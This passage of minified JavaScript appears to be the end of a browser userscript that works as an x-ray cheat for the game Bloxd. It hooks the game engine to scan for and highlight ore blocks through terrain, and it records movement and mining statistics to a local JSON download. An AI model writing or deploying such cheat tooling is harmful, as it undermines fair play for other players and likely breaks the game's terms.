const samples=recordState.samples;
const speeds=samples.map(s=>s.speed).filter(v=>typeof v==="number"&&Number.isFinite(v));
const mineDurations=recordState.mines.map(m=>m.durationMs).filter(Number.isFinite);
const completed=recordState.mines.filter(m=>m.completed).length;
const seconds=recordState.startedPerf?Math.max(0,(performance.now()-recordState.startedPerf)/1000):0;
let distance=0;
for(let i=1;i<samples.length;i++)distance+=Math.hypot(samples[i].x-samples[i-1].x,samples[i].z-samples[i-1].z);
const avg=arr=>arr.length?arr.reduce((a,b)=>a+b,0)/arr.length:null;
return{
startedAt:recordState.startedAt?new Date(recordState.startedPerf).toISOString():null,
endedAt:new Date().toISOString(),durationSec:seconds,samples:samples.length,distanceM:distance,
avgSpeedMps:avg(speeds),maxSpeedMps:speeds.length?Math.max(...speeds):null,
minesStarted:recordState.mines.length+(recordState.currentMine?1:0),minesCompleted:completed,
minesPerMinute:seconds>0?completed/(seconds/60):null,avgMineMs:avg(mineDurations),
maxMineMs:mineDurations.length?Math.max(...mineDurations):null,
byTarget:recordState.mines.reduce((acc,m)=>{const key=m.targetName||String(m.targetId||"unknown");acc[key]=(acc[key]||0)+1;return acc},{})
};
}

function recordDownload(){
const data={kind:"bloxd-xray-movement-recording",version:1,summary:recordSummary(),samples:recordState.samples,mineEvents:recordState.mineEvents,mines:recordState.mines};
const blob=new Blob([JSON.stringify(data)],{type:"application/json"}),url=URL.createObjectURL(blob),a=document.createElement("a");
a.href=url;a.download="bloxd-movement-"+new Date().toISOString().replace(/[:.]/g,"-")+".json";
document.body.appendChild(a);a.click();a.remove();setTimeout(()=>URL.revokeObjectURL(url),1000);
return data.summary;
}
function setRecording(on){
if(on&&!recordState.active){
Object.assign(recordState,{active:true,startedAt:Date.now(),startedPerf:performance.now(),samples:[],mineEvents:[],mines:[],currentMine:null,lastSampleAt:0});
lastTargetKey="";showToast("RECORDING movement/mining started");
}else if(!on&&recordState.active){
if(recordState.currentMine)recordFinishMine(performance.now(),false);
recordState.active=false;
const s=recordSummary();
showToast("Recording stopped: "+s.samples+" samples, "+s.distanceM.toFixed(1)+"m, "+s.minesCompleted+" blocks broken");
try{recordDownload()}catch{}
}
CFG.recordMovements=recordState.active;saveCfg();updateStatus();
return recordState.active;
}

function frame(){
requestAnimationFrame(frame);
engine=findEngine();
if(!engine)return;
ensureOverlay();
const now=performance.now();
refreshCameraRay();updateRayBasis();
if(now-lastPosCheck>250){
lastPosCheck=now;
try{
let p=null;
try{p=engine.getPositionView(engine.localPlayerId)}catch{}
if(!p&&typeof engine.getCameraPosition==="function")p=engine.getCameraPosition();
if(p){selfPos=[p[0],p[1],p[2]];posMisses=0}
else if(++posMisses>10){selfPos=null;queue=[];queueIndex=0;queueCenter=null;byChunk.clear();protectorChunks.clear()}
if(selfPos&&queueCenter){
const dx=selfPos[0]-queueCenter[0],dy=selfPos[1]-queueCenter[1],dz=selfPos[2]-queueCenter[2];
if(dx*dx+dy*dy+dz*dz>64)rebuildQueue();
}
if(selfPos&&(!queueCenter||now-lastRebuild>10000))rebuildQueue();
try{
const c=camApi(),t=c?c.tanHalfFovY:engine.tanHalfFovY;
exactFov=t>0?2*Math.atan(t)*180/Math.PI:null;
}catch{}
}catch{}
}
if(!oreIds.size)rebuildOreIds();
recordTick(now);
if(selfPos&&!mouseHeld)pumpScan(CFG.scanBudgetMs);
updateEngineHighlights();drawFrame(false);
if(now-lastStatus>250){lastStatus=now;updateStatus()}
}

window.addEventListener("keydown",ev=>{
if(ev.repeat)return;
const tag=document.activeElement&&document.activeElement.tagName;
if(tag==="INPUT"||tag==="TEXTAREA")return;
switch(ev.code){
case"F2":CFG.xray=!CFG.xray;if(!CFG.xray)clearEngineMeshes();saveCfg();updateStatus();ev.preventDefault();break;
case"F5":byChunk.clear();protectorChunks.clear();queue=[];queueIndex=0;scanPauseUntil=0;ev.preventDefault();break;
case"F4":toggleMenu();ev.preventDefault();break;
case"F6":CFG.fov=Math.max(40,CFG.fov-5);saveCfg();ev.preventDefault();break;
case"F7":CFG.fov=Math.min(110,CFG.fov+5);saveCfg();ev.preventDefault();break;
case"F9":setRecording(!recordState.active);ev.preventDefault();break;
}
});
window.addEventListener("mousedown",ev=>{if(ev.button===0)mouseHeld=true},true);
window.addEventListener("mouseup",ev=>{if(ev.button===0)mouseHeld=false},true);
window.addEventListener("blur",()=>mouseHeld=false);
window.addEventListener("resize",syncSize);
try{new ResizeObserver(syncSize).observe(document.documentElement)}catch{}
window.addEventListener("pagehide",clearEngineMeshes);
requestAnimationFrame(frame);
})();
